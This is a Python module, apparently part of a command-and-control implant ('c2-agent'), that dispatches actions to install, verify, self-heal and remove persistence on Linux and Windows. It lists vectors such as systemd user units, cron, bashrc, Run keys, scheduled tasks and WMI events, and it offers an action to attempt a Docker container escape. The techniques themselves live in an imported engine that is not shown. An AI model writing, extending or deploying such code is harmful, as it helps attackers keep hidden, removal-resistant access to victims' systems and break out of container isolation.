"""
Persistence Module — Self-healing persistence with signed manifest,
multi-vector installation (Linux/Windows), container awareness, and rollback.

Actions:
  - install: install persistence vectors
  - install_all: install multiple vectors
  - verify: verify all installed vectors
  - heal: heal failed vectors (self-healing)
  - verify_and_heal: verify + heal in one call
  - remove: remove specific vector
  - remove_all: clean uninstall
  - status: show persistence status
  - detect_container: detect container environment
  - escape_container: attempt Docker escape
  - list_vectors: list available vectors
"""
import asyncio
from typing import Any, Dict

try:
    from ._shared import ok, fail
except ImportError:
    from _shared import ok, fail
from .persist_engine import PersistenceManager, ContainerDetector


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Persistence management actions."""
    params = params or {}
    action = str(params.get("action", "list_vectors")).lower()

    # In production, crypto_key comes from agent.crypto.session_key
    crypto_key = params.get("_crypto_key", b"0" * 32)
    agent_id = params.get("agent_id", "agent-1")
    agent_path = params.get("agent_path", "/tmp/c2-agent")

    mgr = PersistenceManager(
        agent_id=agent_id,
        agent_path=agent_path,
        crypto_key=crypto_key,
        signing_key_b64=params.get("_signing_key"),
        verify_key_b64=params.get("_verify_key"),
    )

    # Load existing manifest
    mgr._load_manifest()

    if action == "list":
        return {"success": True, "methods": {"linux": ["systemd_user", "cron", "bashrc", "profile", "at", "rc.local"], "windows": ["run_key", "scheduled_task", "startup_folder", "wmi_event"]}, "note": "Available persistence methods"}
    if action == "install":
        vector = params.get("vector")
        args = params.get("args", {})
        if not vector:
            return fail("vector required")
        result = await mgr.install_vector(vector, args)
        return ok(**result)

    elif action == "install_all":
        vectors = params.get("vectors", [])
        args_map = params.get("args_map", {})
        if not vectors:
            return fail("vectors list required")
        result = await mgr.install_all(vectors, args_map)
        return ok(**result)

    elif action == "verify":
        result = await mgr.verify_all()
        return ok(verification=result)

    elif action == "heal":
        entry_id = params.get("entry_id")
        if not entry_id:
            return fail("entry_id required")
        result = await mgr.heal_vector(entry_id)
        return ok(**result)

    elif action == "verify_and_heal":
        result = await mgr.verify_and_heal()
        return ok(**result)

    elif action == "remove":
        entry_id = params.get("entry_id")
        if not entry_id:
            return fail("entry_id required")
        result = await mgr.remove_vector(entry_id)
        return ok(**result)

    elif action == "remove_all":
        result = await mgr.remove_all()
        return ok(**result)

    elif action == "status":
        # Load manifest first
        mgr._load_manifest()
        return ok(status=mgr.get_status())

    elif action == "detect_container":
        result = await mgr.detect_container()
        return ok(container=result)

    elif action == "escape_container":
        result = await mgr.try_container_escape()
        return ok(**result)

    elif action == "list_vectors":
        return ok(vectors={
            "linux": ["systemd_user", "cron", "bashrc", "profile"],
            "windows": ["run_key", "scheduled_task", "service", "startup_folder", "wmi"],
        })

    elif action == "start_auto_heal":
        interval = params.get("interval", 300)
        mgr.start_auto_heal(interval)
        return ok(started=True, interval=interval)

    elif action == "stop_auto_heal":
        mgr.stop_auto_heal()
        return ok(stopped=True)

    return fail(f"Unknown action: {action}")